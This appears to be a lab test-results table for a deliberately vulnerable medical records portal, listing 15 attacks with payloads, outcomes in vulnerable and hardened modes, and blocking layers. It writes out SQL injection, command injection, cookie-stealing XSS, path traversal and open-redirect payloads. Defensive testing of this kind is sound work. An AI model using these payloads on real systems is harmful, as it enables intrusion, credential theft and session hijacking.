| Test | Attack | Payload | Vulnerable mode | Secure mode | Blocking layer(s) | Logged by |
|---|---|---|---|---|---|---|
| TC1 | A1 SQLi (tautology) | `' OR '1'='1' --` | EXPLOITED: listed another doctor's patients (Bob Nguyen, Dana Lee) | BLOCKED: HTTP 403, no extra rows | L1 | - |
| TC2 | A1 SQLi (UNION) | `x' UNION SELECT id, username, password, role, display_name FROM users --` | EXPLOITED: dumped users table: usernames + plaintext passwords | BLOCKED: HTTP 403, users table not returned | L1 | - |
| TC3 | A2 OS command inj. | `P001 & echo CMD_INJECTION_OK & whoami` | EXPLOITED: server ran attacker command (whoami -> root) | BLOCKED: HTTP 403, command not executed | L1 | L5 |
| TC4 | A3 Stored XSS | `<script>fetch('http://127.0.0.1:9999/steal?c='+document.cookie)</script>` | EXPLOITED: script runs in the doctor's browser | BLOCKED: note rejected, HTTP 400 | L3 | L5 |
| TC5 | A4 IDOR | `GET /records/2 as alice (owns /records/1)` | EXPLOITED: Alice read Bob's record (diagnosis visible) | BLOCKED: HTTP 403 | L3 | - |
| TC6 | Extra: CSRF | `Forged by evil.example (POST, no token)` | EXPLOITED: note saved without a CSRF token | BLOCKED: HTTP 400, note not saved | L2 | - |
| TC7 | Extra: brute force | `8 wrong passwords for dr_tran` | EXPLOITED: 8 password guesses accepted with no throttling | BLOCKED: locked out after 2 more guesses (HTTP 429; limit is 5 failed logins per IP per minute, shared with the earlier tests) | L1 | L5 |
| TC8 | A1 SQLi (WAF bypass) | `x' OR name LIKE '%` | EXPLOITED: listed another doctor's patients despite the WAF | BLOCKED: HTTP 400, no extra rows | L3 | L5 |
| TC9 | Extra: stolen password | `dr_tran / tran123 (leaked), no phone` | EXPLOITED: signed in as Dr Tran with the password alone | BLOCKED: password accepted, but the one-time code was required and the guess failed | L3 | - |
| TC10 | A7 Path traversal | `../data/pii.key` | EXPLOITED: downloaded data/pii.key (256-bit AES key for the encrypted Medicare numbers and diagnoses) | BLOCKED: HTTP 403, key file not returned | L1 | - |
| TC11 | A8 Mass assignment | `POST /profile display_name=...&role=doctor` | EXPLOITED: patient alice set her own role to doctor; doctor-only pages (search, export) now open | BLOCKED: role unchanged, doctor pages still HTTP 403 | L3 | L5 |
| TC12 | A9 Open redirect | `https://evil.example/portal-login` | EXPLOITED: after a real login the portal redirected to https://evil.example/portal-login | BLOCKED: redirected to /dashboard on the portal itself | L3 | L5 |
| TC13 | A10 Username enum. | `dr_patel vs dr_nobody, wrong password` | EXPLOITED: different messages: 'No account with that username.' vs 'Wrong password.' | BLOCKED: same message and similar time (128 vs 101 ms) | L3 | L5 |
| TC14 | A11 Clickjacking | `<iframe src=/records/1> on evil.example` | EXPLOITED: no X-Frame-Options or frame-ancestors: the record page can be framed under a fake button | BLOCKED: browser refuses to frame it (X-Frame-Options: DENY, CSP frame-ancestors 'none') | L1, L2 | - |
| TC15 | Chain XSS>hijack>RCE | `note script -> doctor cookie -> /export` | EXPLOITED: all 4 steps: patient note -> doctor cookie -> replayed session (MFA skipped) -> command ran on the server | BLOCKED: broken at step 1/4: note with script rejected (HTTP 400) | L3 | L5 |

Median latency of a normal search request (40 requests): vulnerable 2.7 ms, secure 4.5 ms, overhead +1.8 ms.

Security log integrity (L5 hash chain): 43 entries, chain intact. After changing the user name on one blocked event: detected (line 3 (SQLI_PATTERN): MAC mismatch - this line was edited).
